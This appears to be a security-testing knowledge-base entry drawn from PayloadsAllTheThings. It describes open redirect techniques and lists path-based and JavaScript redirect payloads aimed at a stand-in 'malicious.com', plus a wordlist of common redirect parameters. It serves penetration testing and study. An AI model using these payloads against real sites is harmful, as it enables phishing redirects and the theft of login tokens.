---
id: patt-open-redirect-redirect-methods
name: Open Redirect — Redirect Methods
description: Instead of query parameters, redirection logic may rely on the path:
tags: [web, payloadsallthethings, open-redirect, redirect]
stage: search
domain: [web]
phase: expert
source: payloadsallthethings:Open Redirect/README.md
---

## Redirect Methods

### Path-based Redirects

Instead of query parameters, redirection logic may rely on the path:

* Using slashes in URLs: `https://example.com/redirect/http://malicious.com`
* Injecting relative paths: `https://example.com/redirect/../http://malicious.com`

### JavaScript-based Redirects

If the application uses JavaScript for redirects, attackers may manipulate script variables:

**Example**:

```js
var redirectTo = "http://trusted.com";
window.location = redirectTo;
```

**Payload**: `?redirectTo=http://malicious.com`

### Common Query Parameters

```powershell
?checkout_url={payload}
?continue={payload}
?dest={payload}
?destination={payload}
?go={payload}
?image_url={payload}
?next={payload}
?redir={payload}
?redirect_uri={payload}
?redirect_url={payload}
?redirect={payload}
?return_path={payload}
?return_to={payload}
?return={payload}
?returnTo={payload}
?rurl={payload}
?target={payload}
?url={payload}
?view={payload}
/{payload}
/redirect/{payload}
```
